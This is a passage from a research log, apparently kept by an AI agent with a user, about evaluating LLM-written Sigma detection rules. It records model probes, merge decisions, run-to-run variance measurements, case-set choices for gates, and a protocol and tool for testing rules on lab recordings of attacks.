**By the plan's rule** ("keep Change 62 if the primary rises and the gate holds"): the gate holds and the primary
does not rise, so **Change 62 is not merged.** The merge is the user's decision. The branch stays at `e238bf5`;
`main` is unchanged.

**Not done:** the `[DEMO]` (React2Shell and Grixba through B, their rules on the recordings). It needs the Spark
and waits for the user's decision.

## 2026-11-11 (night) — Change 62 merged into `main` against its plan's rule (the user: "yes, merge it"); disclosed

**The decision.** After the result (entry above), the user: "it generated some good results, not extremely good but
like it went good. Why wouldn't we merge?", then "yes, merge it". Change 62 is merged (`96d0537`, `--no-ff` from
`change62-evidence-list` at `e238bf5`). `main`'s backend is identical to the version B the session ran (no difference
under `backend/` between `e238bf5` and the merge).

**How it is reported:** kept against its plan's rule, as Change 53 was kept against its gate (2026-10-17).
- The gate held. The gated scores and the primary leaned toward B (S3u +0.048, S5u +0.023; values in a final rule
  28 → 32 of 87).
- The primary was not met (p = 0.424) and no gain is claimed.
- The costs stay in the notes: more rules per case (3.36 → 4.21); a smaller share of the rules' values in the report
  (0.68 → 0.62).
- Why keep it: it did no measured harm, and its per-item record (items given, those a final rule holds, the
  writer's reason for each item left out) is what the next change builds on.

**Ad hoc readings of B's rows, made while answering the user (not committed code, not cited):**
- Of the 325 items left out with a reason, about half have a reason saying the string is not recorded by the log
  source, though the analysis named one for it. One reason says `cmd.exe` "is not directly detected in
  process_creation but rather in file_event".
- 64 reasons (in 19 cases) say the item is in a rule, but no final rule holds it. Only 4 of those were in a rule
  before review; for 14, a final rule holds the last part of the item's path.
- The share of items in a final rule by list length: up to 10 items 0.49, 11–20 0.45, 21–40 0.31, over 40 0.54.
  No steady fall with length.
- The writer's prompt: median 10,907 tokens, at most 27,620 (the window is 131,072).
- A measure built from these would be fixed in a plan first.

**Chapter notes:** CH4 §4.2 (analysis, generation and record rows) and §4.3; CH6 §6.5p (title and the decision).

**Suite on `main` after the merge:** 1,308 pass (1,288 before, plus Change 62's 20).

**Not done:** the `[DEMO]` (React2Shell and Grixba through `main`, now B's backend, their rules on the recordings;
needs the Spark).

## 2026-11-11 (night) — Probe planned (the user: "yes, plan the probe"): a bigger model as the rule writer only, everything else unchanged; not built, not run

**Why.** The rule writer is where most expert values are lost (the hand-off measure, 2026-11-11 evening). Its notes
(ad hoc readings in the merge entry above, not cited) show two kinds of mistake:
- it says a string is not recorded by a log source that records it;
- it says an item is in a rule that no final rule holds.

Its rules also use fields SigmaHQ never uses with their log source (`rule_health`: 13 of 174 judged rules in the
last session's B). The question for the defence is whether this is the model's knowledge or the pipeline's design.
A bigger model writing the rules, with every other stage and prompt the same, asks it with one variable. The probe
finds out whether that test can be run on the shared Spark, and what it costs, before a session is planned.

**The model** (read on the Spark 2026-11-11, `/api/tags` and `/api/show`; nothing loaded):

| | ours | the probe's writer |
|---|---|---|
| tag, digest | `qwen3-coder:30b`, `06c1097efce0` | `qwen3-coder-next:latest`, `ca06e9e4087c` |
| parameters, quantisation, size | 30.5B, Q4_K_M, 18.6 GB | 79.7B, Q4_K_M, 51.7 GB |
| architecture | `qwen3moe` | `qwen3next`: 512 experts, 10 used per token, 48 blocks |
| capabilities | completion, tools | completion, tools (no thinking, no vision) |
| trained context | 262,144 | 262,144 |
| sampling defaults | temperature 0.7, top_k 20, repeat_penalty 1.05 | temperature 1, top_k 40, top_p 0.95 |

- Our requests set the temperature (the writer's 0.3) and the output limit only. Each model keeps its own other
  defaults. `[DISCLOSE]` That is a difference besides size.
- This is the only coder model on the Spark bigger than ours (memory of 2026-11-09). The qwen3.6 swap (2026-10-17,
  not switched) was a thinking model; this one does not think.

**The constraint.** The Spark keeps one model loaded at a time (`MAX_LOADED_MODELS=1`, seen 2026-10-15).
- A writer on another model means a swap before each writer call and one back for review: at least 2 swaps per
  case, 4 when the case is regenerated (the calls run generation, review, generation, review).
- **Before part 1, the user checks with the lab** that loading a 52 GB model repeatedly on the shared Spark is fine.

**Part 0, offline (tests first; it changes nothing unless set).**
- A setting `OLLAMA_STAGE_MODELS` (e.g. `generation=qwen3-coder-next:latest`). The local client sends the calls of a
  listed stage to that model and every other call to the model as now. Unset, nothing changes.
- It follows `OLLAMA_THINK_STAGES` (`0ad393a`): the stage is the one each call already runs under
  (`stage_scope`). The regeneration is a `generation` call too.
- A stage name the pipeline does not have is refused at start-up, not ignored.
- Recorded: each call's record already names its model; the row's config gains `stage_models`.
- The preflight checks every model the setting names: it is present and answers.
- No prompt changes. Review stays on our model, so the writer's own rules are read before review
  (`pre_review_rules`) as well as after.

**Part 1, the Spark (one request at a time, nothing else on it).**
- Swap times: a one-token request to the bigger model from cold, then to ours, then to the bigger one again. Each
  request's time is recorded.
- The context Ollama gives the loaded bigger model (`ollama ps`). It must hold the writer's largest prompt of the
  last session plus the output limit (27,620 + 12,288 = 39,908 tokens).

**Part 2, three cases end to end**, the three of Change 62's live checks: `17ce9373`, `c5a178bf`, `c601f20d`
(Turla, the longest evidence list).
- **Checks:**
  - CITABLE, no answer cut;
  - every `generation` call recorded with the bigger model and every other call with ours;
  - the first rule runs (S1r);
  - the evidence-list record is kept and its Notes' reasons are read;
  - time per case, with the swaps' share.
- **Read against the same cases in the last session's B rows, descriptive, not cited:** items in a final rule;
  reasons saying an item is in a rule that no final rule holds; reasons saying a string is not logged.

**After the probe, fixed now:**
- A session is planned only if, in all three cases, the format is followed (rules parse, the Notes are read) and
  no answer is cut.
- The probe reports the time per case and the session length it implies. The user decides, with the lab, whether
  that length is acceptable.
- If the swaps make it too long: the other way is two phases (every case's early stages on our model, then every
  writer call on the bigger one, then review on ours). That needs a mode that resumes from a saved context, which
  would be its own change.
- **The session, if planned, gets its own measures in its own plan.** Because of CH7 item 66 (one run per version
  could not see a 4-value change), it should have at least two runs per version. `handoff_compare` would then need
  to read k runs.

**Not in this probe:** splitting the writer's job into steps; the coverage check for evidence items; any other stage
on the bigger model; the `[DEMO]` of Change 62. Nothing from three cases is cited.

**Order:** after the user's OK, part 0 (offline). After the lab's OK, parts 1 and 2.

## 2026-11-12 — The probe revised (the user: "what if we tried making everything on the coder-next?", then "yes, rewrite the plan"): every stage on `qwen3-coder-next`; replaces the writer-only design above; not run

**What changes from the plan above (2026-11-11 night, `6488c06`).** Every stage runs on `qwen3-coder-next:latest`,
not only the rule writer. The model, its details and the disclosures are those of that entry. Part 0 (the per-stage
setting `OLLAMA_STAGE_MODELS`) is not built: it is not needed.

**Why:**
- **No pipeline code.** `OLLAMA_MODEL=qwen3-coder-next:latest` on the command line moves every stage. Each row
  records the model (`config.primary_model`, and `model` on every call), and the preflight reads the same variable.
  This is how the qwen3.6 test ran (2026-10-16).
- **Fewer swaps on the shared Spark.**
  - Writer only: 2 to 4 swaps in every case of the bigger model's version, so 84 to 168 per run of the 42 cases.
  - Every stage, with the session run in blocks of cases: one swap per block. The session script has a block
    setting.
- **It is a model ablation** (the professor asked for ablations, 2026-10-28). It also answers the system's question:
  would the whole pipeline do better on the bigger model?

**What is given up, disclosed:**
- **A change in the scores cannot be put on the writer alone,** because the writer's inputs change too.
  - The hand-off measure still splits the losses: values never given to the writer (the stages before it) against
    values given and not written (the writer).
  - If the result moves, the writer-only design (the plan above) can follow to place it.
- **The prompts were tuned on `qwen3-coder:30b` over 62 changes.** That was one reason the qwen3.6 swap failed its
  gate (2026-10-17). `qwen3-coder-next` is the same family and does not think, but whether the prompts carry over is
  not known; the probe checks it.
- **Every stage's answer format is now at stake,** not only the writer's YAML: the PoC, attack-vector and analysis
  stages answer in JSON at T = 0; review answers in its own text format.

**Before the Spark parts:** the user checks with the lab that a 52 GB model may be loaded on the shared Spark for
hours, with a swap per block.

**Part 1, the Spark (one request at a time, nothing else on it):**
- The preflight with `OLLAMA_MODEL=qwen3-coder-next:latest` must pass: tunnel, the model answers, context, tests,
  smoke.
- **The context** Ollama gives the loaded model (`ollama ps`) must equal our model's, 131,072 tokens, so no stage's
  prompt fits differently. Below that, stop and report.
- **Swap times:** a one-token request to the bigger model from cold, then to ours, then to the bigger one again.
  Each request's time is recorded.

**Part 2, three cases end to end, every stage on the bigger model.** The three of Change 62's live checks:
`17ce9373`, `c5a178bf`, `c601f20d` (Turla, the longest evidence list). Code = `main` (`6488c06`, the merged
Change 62).
- **Checks:**
  - every call recorded with `qwen3-coder-next:latest`;
  - CITABLE, no answer cut, no failed call;
  - each stage's answer read as its own format:
    - the attack-vector answer ok, not salvaged or failed (`change_measures.attack_vector_answer`);
    - the analysis's indicators present, each with a log source;
    - review's answer read;
  - the first rule runs (S1r);
  - the evidence-list record kept and its Notes' reasons read;
  - time and tokens per case.
- **Read against the same cases in the last session's B rows** (the same backend on `qwen3-coder:30b`; descriptive,
  not cited):
  - time per case;
  - items in a final rule;
  - reasons saying an item is in a rule that no final rule holds;
  - reasons saying a string is not logged.

**After the probe, fixed now:**
- **A session is planned only if all three cases pass every check.** If a stage's format fails, the probe stops
  there. The writer-only design is then the fallback: it keeps the tuned stages on our model.
- **The probe reports the time per case and the session length it implies.** The user decides, with the lab,
  whether that length is acceptable.
- **The session, if planned, gets its own measures in its own plan.** Its outline:
  - A = `main` on `qwen3-coder:30b`, B = the same code on `qwen3-coder-next:latest`; only `OLLAMA_MODEL` differs;
  - blocks of several cases to limit swaps, the block size fixed in its plan;
  - at least two runs per version (CH7 item 66);
  - `handoff_compare` extended to read k runs, tests first, before the rows are read;
  - the session script given a model per version.

**Not in this probe:** prompt changes for the bigger model; splitting the writer's job; the coverage check for
evidence items; the `[DEMO]` of Change 62. Nothing from three cases is cited.

**Order:** after the lab's OK, parts 1 and 2 in one sitting.

## 2026-11-12 — The probe's result (every stage on `qwen3-coder-next`): it stops at its own rule — two answers ran into repetition loops; one Notes form the parser does not read

Run after the lab's OK (the user: "Lab said OK"). Code `d2f1b17` (backend unchanged since the merge `96d0537`).
Every request was sent one at a time; nothing else was on the Spark.

**Part 1, the Spark:**
- **Swap times**, one-token requests to `/api/generate`, in turn:

  | request | loaded before | load time |
  |---|---|---|
  | the bigger model, from cold | nothing | 8.7 s |
  | ours | the bigger model | 6.9 s |
  | the bigger model again | ours | 9.8 s |

- **Context:** the loaded bigger model got 131,072 tokens (`/api/ps`), the same as ours. It took 55.9 GB, all in
  the GPU's memory.
- **The preflight** with `OLLAMA_MODEL=qwen3-coder-next:latest` passed: tunnel, model, context 131,072, tests 1,308,
  smoke 2 rows CITABLE.

**Part 2, the three cases** (`eval/results/next_probe.jsonl`, 17.5 minutes; read with `summarise`,
`change_measures.attack_vector_answer`/`review_returned` and `compare_runs.metric_value`):
- **Passed:**
  - every call was recorded with `qwen3-coder-next:latest` (18 calls);
  - CITABLE, 0 errors, no failed call;
  - the attack-vector answer was `ok` in all 3;
  - the analysis's indicators carry a log source (1 of 202 without one, in Turla);
  - review's answer was read in all 3;
  - the first rule runs in all 3.
- **Failed: 2 answers were cut at the 12,288-token limit, in 2 of the 3 cases. Both were repetition loops.**
  - **CVE-2024-35250 (`17ce9373`), the writer's regeneration:** the answer repeated `'C:\Windows\Tasks\'` as list
    items until the limit (234 s). The request samples (T = 0.3), so it was asked again (Change 58), and the second
    answer finished (1,751 tokens).
  - **Turla (`c601f20d`), the analysis:** the answer repeated one domain indicator until the limit (234 s). The
    salvage kept the indicators (171, against 56 from our model on the same case) and lost the answer's other
    fields. The analysis runs at T = 0, so it is not asked again.
  - `[UNMEASURED]` A possible cause: our model's defaults include `repeat_penalty` 1.05, while the bigger model's
    defaults name none (the table in the plan above). Not tested.
- **Failed as the plan states it, but a gap in our record: one case's Notes were not read.**
  - In CVE-2024-35250 the writer wrote its reasons as "Evidence E10 (`…`) is not directly observable …",
    "Evidence E11–E14 … are covered in Rule 2" and "Evidence E1–E9 … are kernel-internal and not logged in
    user-mode telemetry".
  - Read by hand, they account for all 14 items. `evidence_reasons` reads only a line that starts with the item
    number, so it read none.

**Beside the same cases on our model** (`c62pkg_B-c62.jsonl`, the same backend; descriptive, three cases, not
cited):

| case | seconds (ours) | tokens (ours) | rules (ours) | items in a final rule (ours) |
|---|---|---|---|---|
| `17ce9373` | 476 (170) | 109,826 (69,226) | 2 (3) | 3 of 14 (3 of 14) |
| `c5a178bf` | 126 (102) | 34,689 (37,148) | 3 (7) | 2 of 10 (8 of 9) |
| `c601f20d` | 448 (224) | 126,178 (63,652) | 3 (3) | 8 of 33 (2 of 49) |

- Time per case: mean 350 s against 165 s, about 4.1 hours for a run of 42 cases at that rate.
  - Each loop cost 234 s. Without those two calls the mean is 194 s.
  - Three cases do not give a reliable rate.
- Items in a final rule: 13 of 57 against 13 of 72.
- Reasons read that say a string is not logged: 1 against 57 (the ad hoc patterns of 2026-11-11; the first case's
  reasons not read).

**By the plan's rule** ("a session is planned only if all three cases pass every check … the writer-only design is
then the fallback"): **no session on every stage is planned.**
- The writer-only fallback keeps the analysis on our model, so the analysis loop would not occur there. The
  writer's loop could, and it is asked again because the writer samples.
- What follows is the user's decision. Options:
  - the writer-only design (the plan of 2026-11-11 night, part 0 first);
  - test whether a repeat penalty on the bigger model stops the loops, then probe again. That changes a sampling
    setting, so it would need its own plan, and the lab's OK if it means a model variant on the Spark.
- Either way, the parser should read the "Evidence E10 …" form, tests first, as with the gaps fixed in `72c4694`
  and `e238bf5`.

The bigger model stays on the Spark until Ollama unloads it; the next request to ours loads ours (about 7 s).

## 2026-11-12 — Repeat-penalty test planned (the user: "yes, plan it"): does our model's repeat penalty stop the bigger model's loops? Not built, not run

**Why.** The probe (entry above) stopped at its own rule. Two answers on `qwen3-coder-next` repeated a string until
the output limit: Turla's analysis (T = 0, not asked again; the answer's other fields lost) and one regeneration
(T = 0.3, asked again). One possible cause is the sampling setting the two models do not share.

**What the docs say** (read 2026-11-12 on docs.ollama.com and the `openai/openai.go` source; no version or date on
the pages):
- **The Modelfile table:** `repeat_penalty` "Default: 1.0, disabled"; `repeat_last_n` "Default: 64".
  - Ours sets `repeat_penalty 1.05` in its own parameters (`/api/show`, 2026-11-11).
  - The bigger model sets none, so it runs with the penalty off.
- **The OpenAI-compatible endpoint our client uses** (`/v1/chat/completions`):
  - It passes `temperature`, `top_p`, `seed`, `stop`, `max_tokens`, `frequency_penalty` and `presence_penalty` on as
    Ollama options.
  - It has no `repeat_penalty` field and no way to pass Ollama options through.
  - So our client cannot send the same penalty ours has. The two OpenAI-style penalties are a different mechanism.
- **Not found:** whether the engine that runs the bigger model's architecture (`qwen3next`) applies these
  penalties. The test below shows it on the case that looped.
- Our client sends the temperature and the output limit only, and no penalty (`backend/llm_client.py`, read
  2026-11-11).

**The design: the same penalty as ours, set on the model.**
- A variant on the Spark, `qwen3-coder-next-rp`: `FROM qwen3-coder-next:latest` with `PARAMETER repeat_penalty
  1.05`. Everything else stays the model's own defaults.
- The exact create call is checked against the Spark's Ollama (0.34.1) before it is used. The variant's digest and
  parameters are read back (`/api/show`) and logged.
- No pipeline code: `OLLAMA_MODEL=qwen3-coder-next-rp` selects it, and the rows record the name.
- `[DISCLOSE]` This departs from the bigger model's own defaults. The value is our model's, so the two then share the
  setting.
- **The lab's OK first:** this adds a model tag on the shared Spark. Whether it stores a second copy of the 51.7 GB
  weights is read back (`/api/tags`) after creating it.
- **If the lab declines:** the fallback is the request route (`presence_penalty` or `frequency_penalty`), which
  needs a client change, tests first, and its own plan; or the writer-only design.

**Part 0, offline (tests first): the Notes parser reads the "Evidence E10 (…) is …" form** the bigger model wrote.
- This is a record gap like those fixed in `72c4694` and `e238bf5`; prompts unchanged. It goes on `main` before the
  runs below.
- It is checked on the probe's saved notes: CVE-2024-35250's reasons must account for all 14 items.

**Part 1, does the loop recur, and does the penalty stop it?** Turla (`c601f20d`), every stage on the bigger model,
twice, one request at a time:
1. on `qwen3-coder-next:latest`, as in the probe (the control);
2. on `qwen3-coder-next-rp`.

The analysis runs at T = 0, so the control should repeat the probe's answer if the server is deterministic enough.
- **Read:** the analysis's answer cut or not, its output tokens, the indicators listed. A repeated value is a value
  that occurs more than once in the list.
- **Reading, fixed now:**
  - **The control loops again and the variant does not:** the penalty is the likely fix. Go to part 2.
  - **The control does not loop:** the loop does not reproduce, and the cause is not shown. Part 2 runs on the
    variant anyway, and the note says the cause is unknown.
  - **Both loop:** the penalty does not stop it, or the engine does not apply it. No part 2; the writer-only design
    or the request route is the user's choice.

**Part 2, the three cases on the variant** (`17ce9373`, `c5a178bf`, `c601f20d`), every stage on it. The same checks
as the probe, all of which must pass:
- every call recorded with `qwen3-coder-next-rp`;
- CITABLE, no answer cut, no failed call;
- every stage's answer read;
- the first rule runs;
- the Notes' reasons read with part 0's parser.

Descriptive beside our model's rows on the same cases, as in the probe: time, tokens, rules, items in a final rule.
Not cited.

**After, fixed now:**
- **All three pass:** a session is planned in its own entry, with its own measures:
  - A = the last session's B rows (`c62pkg_B-c62.jsonl`, the same backend on our model), reused after the user's
    question "why are we running A again ? we just ran it" (2026-11-12). The match of code, Ollama version, model
    digest and settings is checked and disclosed;
  - B = the variant, two runs;
  - no swaps during the session.
- **Any check fails:** no session; the user chooses between the writer-only design and stopping the model question.

**Not in this test:** other sampling settings (temperature, top_k, top_p stay each model's own); prompt changes;
splitting the writer.

**Order:** part 0 offline after the user's OK; the lab's OK for the variant; then parts 1 and 2 in one sitting.

## 2026-11-12 — The repeat-penalty test's part 0 built (the user: "yes, build it"): the Notes parser reads "Evidence E10 (…) is …"; tests first

**The gap** (the probe, entry above): on `qwen3-coder-next` the writer wrote its reasons as "- Evidence E10 (`…`) is
not directly observable …" and "- Evidence E11–E14 (…) are covered in Rule 2 …". `evidence_reasons` read a line only
when it starts with the item number, so it read none of them.

**The change** (`backend/pipeline/evidence.py`, Change 62's record; prompts unchanged): such a line may name the item
as evidence before its number (`Evidence E10`, also in bold). A line that mentions an item later in a sentence is
still not a reason.

**Tests first** (`tests/test_change62_evidence_list.py`, 2 new):
- the "Evidence E10 (…)" form, a range and the bold form are read;
- an item named mid-sentence is not.

The first failed before the change, the second passed before and after. Suite: 1,310 pass.

**Checked on the saved notes,** the parser before (`63254a5`) against after:
- the probe's CVE-2024-35250 (`next_probe.jsonl`): its reasons now account for all 14 items. 3 are in a final rule,
  14 have a reason, none has neither.
- **No other note reads differently:** the last session's B rows (42), Change 62's live checks (3 and 3), and the
  probe's other two cases. No reason changed or was lost.
- The rows' saved records are not rewritten: they keep what the parser of their run read.

**Next:** the lab's OK for the variant `qwen3-coder-next-rp`, then parts 1 and 2 of the plan (2026-11-12).

## 2026-11-12 — The same code twice: how much two runs of one version differ (the user: "yes, build it"); post-hoc, descriptive

**The two runs.** `c61pkg_B-combined.jsonl` (code `08df833`, 2026-11-11 morning) and `c62pkg_A-main.jsonl` (code
`0caaf57`, 2026-11-11 evening): no difference under `backend/` between the two commits. The same 42 Windows/Linux
tuning cases, the same model tag, web search off, the same settings in every row's config.
- **The inputs were the same in all 42 cases:** the first prompt the pipeline sends has the same tokens and
  characters in both runs (the PoC call in 22 cases, the attack-vector call in the 20 without one).
- The rows' `text_chars` differ in all 42. That is the harness's own count, which follows `main`'s reader, and
  `main` got Change 61's reader between the two runs; the pipeline's reader was the same.
- Not planned as a measurement: the rows existed and several of their numbers had been read. Committed tools only.

**Temperature 0 does not repeat on the Spark.**
- The attack-vector call (T = 0) got the same prompt (tokens and characters) in 24 cases: its answer is identical
  in 3 of them.
- The PoC call (T = 0) got the same prompt in 22 cases: its answer has the same length in 4.
- So the two runs differ from the first model call on, not only at the writer (T = 0.3). No final rule set is
  identical in any of the 42 cases; the first rule has the same log source in 35.
- The cause is not known. `[DISCLOSE]` Change 58's note in the client ("at temperature 0 an identical request gets
  the identical answer") holds for an immediate resend at most, not between runs.

**The table** (`compare_arms`, paired bootstrap 95% CI; `footprint_measures`; `handoff_compare`; `rule_health`'s
saved summaries; second run minus first):

| measure | run 1 | run 2 | difference |
|---|---|---|---|
| S1r, the first rule runs | 1.000 | 1.000 | 0 |
| S3u, right log source | 0.405 | 0.405 | 0, CI [−0.071, +0.071]; 2 cases flip, one each way |
| **S5u, right fields** | 0.218 | 0.265 | **+0.047, CI [+0.004, +0.103]** |
| S5vu, values | 0.059 | 0.043 | −0.016, CI [−0.038, +0.001] |
| S4, ATT&CK F1 (29 cases) | 0.128 | 0.077 | −0.051, CI [−0.124, +0.014] |
| rules per case | 3.33 | 3.36 | +0.024, CI [−0.286, +0.333]; the count differs in 23 cases |
| **cases with a parent-process rule (M2)** | 21 | 15 | only run 1: 11, only run 2: 5; McNemar p = 0.210 |
| **expert values in a final rule (of 87)** | 24 | 28 | only run 1: 4, only run 2: 8; p = 0.388 |
| … without the two file-list cases (of 70) | 23 | 24 | only run 1: 4, only run 2: 5; p = 1.000 |
| values given and not written | 44 | 38 | |
| indicator values in a final rule | 3 of 32 | 7 of 31 | |
| rules; share of their values in the report | 140; 262/389 = 0.67 | 141; 276/406 = 0.68 | |
| rules with a field SigmaHQ never uses | 9 | 8 | |
| cases regenerated | 15 | 16 | |
| patterns from the four unlogged places used | 18 | 12 | |

**What it says:**
- **The paired interval does not cover run-to-run variation.** For S5u it excludes 0 between two runs of the same
  code. The gate ("not entirely below 0") and any claim ("entirely above 0") rest on that interval: with one run per
  version, an interval that just clears 0 is not evidence of a change.
  - Change 53 was held back for S5u −0.043 with an interval below 0 (2026-10-17). The user's reading then, "it
    could be just because of the run", is what this table shows can happen.
  - Change 62's S5vu +0.047 [+0.011, +0.092] was not claimed; that stands.
- **Stable between the runs:** S1r, S3u, the number of rules, the share of rule values in the report, unused
  fields, cases regenerated.
- **Not stable:** S5u; the parent-process cases (16 of 42 flip); the expert values in a final rule (12 of 87
  flip); the indicator channel's count; the unlogged-pattern count.
  - Change 62's primary over all cases (5 against 9 discordant values) is the size of this table's (4 against 8).
    Without the file-list cases Change 62 had 2 against 9, and the same code has 4 against 5: a hint, not a result.
  - Change 59's unlogged-pattern measure (15 → 18, "not fewer") is inside 18 against 12.
- **The mechanical results are far outside it:** "do not use" hits 18 → 0 (Change 57), rules per case 4.69 → 3.33
  (Change 59).

**More cases** (a projection from this table, assuming other cases vary as these 42 do): the per-case S5
difference between the two runs has a standard deviation of 0.165, so the run-to-run half-width (1.96 sd / √n) is
±0.050 at 42 cases, ±0.035 at 86, ±0.028 at 130, ±0.022 at 220.
- In scope in the frozen corpus: 220 cases. Tuning 42, held-out 45, confirmation set 2 44, confirmation set 3 43
  (never run), in no set 46.

**Summaries:** `eval/results/footprint_measures_same_code_twice.json`, `handoff_compare_same_code_twice.json`; the
`compare_arms` lines are in this entry; rule health from `rule_health_c61pkg.json` and `rule_health_c62pkg.json`.

## 2026-11-12 — More reports for the gates, only from sets already used (the user's decision); the never-run cases stay never run

**The user:** "I think we can use the 42 but I don't want to use the other 46 that are in no set, we would be using
the whole data set for training, I don't like that. Why don't we use others we have already used before."

**The sets, in scope (Windows/Linux), from the frozen corpus** (counted 2026-11-12): 220 cases.

| set | in scope | state | role from now |
|---|---|---|---|
| tuning (seed 0) | 42 | run many times, read case by case | gates; the only set whose failures are read case by case |
| held-out (`manifest_heldout.jsonl`) | 45 | run; confirmed Phase 2, the May-vs-now rerun | gates, numbers only |
| confirmation set 2 (`manifest_confirm2.jsonl`) | 44 | run for single changes | gates, numbers only |
| confirmation set 3 (`manifest_confirm3.jsonl`) | 43 | never run | kept for the final evaluation |
| in no set | 46 | never run | kept |

- **A gate may use up to the 131 cases already used.** Which of them, and how many runs per version, is fixed in
  each change's plan.
- **Case-by-case reading stays on the 42.** On the other 89 used cases only the numbers are read, as CH5 §5.6b
  already asks for held-out cases, so changes are not designed on them.
- `[DISCLOSE]` From now on the held-out set and confirmation set 2 are not confirmation sets for changes gated on
  them. What they confirmed before today stands.
- **The 89 never-run cases** (confirmation set 3 and the 46) are the fresh cases for the final evaluation.
- **Cost, a projection:** at the last session's 135 s per case, 131 cases take about 4.9 hours per version per run.
  The run-to-run half-width on S5 projected for 130 cases is ±0.028, against ±0.050 for 42 (entry above).

## 2026-11-12 — R14 planned (the user: "write the test protocol"): the real-attack test — rules written from a public report, run on the recording of the attack; nothing built, nothing run

**What it is for.** Every score so far compares a rule with one expert's rule. This asks the question the scope
decision of 2026-10-19 put first: does a rule the pipeline writes fire on the attack's own logs? The user will run
at least 10 more attacks on the lab VM. With so few it is a demonstration and a source of failures to read, not a
detection rate.

**Who does what.**
- The user chooses and runs the attacks in the lab, with the lab's authorisation. This protocol starts at the
  recording. Nothing about how an attack is run goes in the repository.
- Recordings and lab notes stay local (`EVTX Examples/`, not in git). Only counts, record numbers, process names
  and rule titles are written, as in R12.5.

**Recording 1 exists: ActiveMQ** (CVE-2023-46604, the user's VM, exported 2026-10-23; 17,691 Sysmon events, process
events only).
- R12.5 (2026-11-05): the experts' pack caught it with one rule at medium, on the first step; our 15 rules of then
  caught nothing.
- It is a design case: D1 and Change 54 came from it. Here it is a development recording, the check of the tool,
  and a demonstration on today's pipeline.

**1. The list, written by the user before any generation.** For each attack:
- a name (the CVE or the tool);
- the public report the pipeline will read (its URL). It is someone else's description of the attack, not the lab's
  own steps;
- whether the corpus has a case for it. If so, that case's expert rule is a reference, and its set is named;
- development or test.
  - Default: by the list's order, the first new attack development, the second test, and so on.
  - An attack whose report is in the tuning set is development.
  - The user may fix another split, before the first generation.
- A report from the never-run cases counts as spent for the report measures from then on, and is listed.

**2. What each recording needs** (so that a rule can be tested at all):
- **One export per attack**, from a log cleared or marked before the attack; the start and end times noted.
- **The channels:** Sysmon with process creation, network connection, file creation, registry, image load, DNS query
  and process access; the Security log; PowerShell script-block logging.
  - ActiveMQ's recording held process events only, so rules on any other log source could not fire.
  - The channels each recording holds are listed with its result.
- **The same Sysmon configuration** for every recording and for the baseline.
- **A baseline:** the same VM and configuration, ordinary use, no attack; one recording, at least as long as the
  longest attack recording.
- **The entry process,** named by the user for each attack: the program the attack comes in through.

**3. Attack events, from the recording alone, before any rule** (R12.5's definition, made general):
- the Sysmon events of every process that descends from the entry process (`ParentProcessGuid`), inside the
  attack's time window. The entry process itself is not one;
- the events of the other captured kinds made by those processes (their `ProcessGuid`);
- `conhost.exe` is listed and not counted, as before;
- the counts go in the log before any rule runs on the recording;
- an attack that leaves no process chain gets its attack events fixed in its own log entry first.

**4. The rules.**
- Generated through the harness as in every evaluation run: web search off, `main` at a named commit, the report's
  pages saved.
- **Three generations per report,** because two runs of the same code differ (entry above).
- The final rules, each run on its own (as `rules_on_recording` does). The pipeline never sees a recording.

**5. The engines.** Hayabusa with the settings R12.2 validated gives the result; Zircolite is the cross-check
(`compare_engines`). A rule an engine cannot run, or whose log source the recording does not hold, is "not
testable", never 0 matches.

**6. Measures, fixed now.**
- **Primary: caught.** In one generation, an attack is caught when at least one generated rule of level medium or
  higher matches at least one counted attack event (R12.5's definition).
  - Per attack: caught in how many of the 3 generations.
  - Headline: the attacks caught in at least 2 of 3.
- **How far:** the counted events matched, of those counted; the earliest one matched.
- **References on the same recording:**
  - the corpus case's expert rule, where there is one;
  - Hayabusa's own pack at medium or higher, as in R12.5.
- **Noise:** each generated rule's matches on the baseline, and the rules with at least one; the same for the expert
  rules that caught. Matches on other events of an attack recording are listed, not called false positives.
- **Not testable** rules are counted apart.

**7. Development and test.**
- **Development recordings:** results are read rule by rule, and the failures suggest changes, as D1 did. A change
  is kept by its own plan's gate on the report sets, never by a development recording.
- **Test recordings:** no generated rule runs on them until the pipeline is frozen. Then once, three generations.
  Their attack events may be counted earlier, since that uses the recording alone.

**8. What it lets the thesis say, and its limits.**
- The sentence: "of N attacks run in the lab, the rules written from a public report alone caught X in at least 2 of
  3 generations; the experts' pack caught Y."
- `[DISCLOSE]` Limits:
  - N is small;
  - one VM and one logging configuration;
  - each attack was run once;
  - the attacks are those the lab could run, not a sample of the corpus;
  - "caught" is one matched event, not the whole attack;
  - the baseline is one VM's ordinary use.

**9. To build, tests first, after the user's OK:** `eval/attack_on_recording.py`. It makes `pack_on_recording`
general: the entry process and the window as arguments, several channels, the baseline, rows of several runs.
- **Its check:** on the ActiveMQ recording it must reproduce R12.5: 11 attack events, 9 counted; the pack catching
  with one rule at medium on record 17660; our 15 rules of then catching nothing.

**Order:** R14.1 the list; R14.2 the tool; R14.3 ActiveMQ on today's pipeline; R14.4 the development recordings as
they are made; R14.5 the test recordings, once, at the end.

## 2026-11-12 — The gate set made smaller (the user: "around 80"): tuning 42 + confirmation set 2 44 = 86; the held-out set stays out of the gates

**The user:** "maybe 131 is too much, like around 80 I think is good." This replaces the 131 of the entry above; the
rest of that entry stands (case-by-case reading only on the 42; the 89 never-run cases stay never run).

| set | in scope | role from now |
|---|---|---|
| tuning (seed 0) | 42 | gates; failures read case by case |
| confirmation set 2 (`manifest_confirm2.jsonl`) | 44 | gates, numbers only |
| held-out (`manifest_heldout.jsonl`) | 45 | not in the gates |
| confirmation set 3, and in no set | 43 + 46 | never run; kept for the final evaluation |

- **Which used set joins the 42 was not said by the user; confirmation set 2 is proposed** because the held-out set
  carries the May-vs-now comparison. Kept out of the gates, it can carry that comparison again with the final
  pipeline. The user can swap the two before the first run on 86.
- **Cost, a projection:** 86 cases at 135 s is about 3.2 hours per version per run. The projected run-to-run
  half-width on S5 is ±0.035, against ±0.050 for 42.

## 2026-11-12 — R14.2: the real-attack tool built (the user: "build the recording tool"), tests first; on the ActiveMQ recording it reproduces R12.5

**The tool:** `eval/attack_on_recording.py`, tests `tests/test_attack_on_recording.py` (20, written before it; the
engines are never run in them). It makes `pack_on_recording` general, as the protocol's step 9 asks:
- **The entry process is an argument:** its program name and a part of its command line, or the record number of
  its start.
- **Attack events:** the events of the entry process's descendants (`ParentProcessGuid`), with events of other kinds
  given to the process that made them (`ProcessGuid`, or `SourceProcessGuid`), inside a time window when one is
  given. The entry process is not one; `conhost.exe` is listed, not counted.
- **Rule sets:** a generation's final rules from its row (one file per generation), a folder of saved rules, the
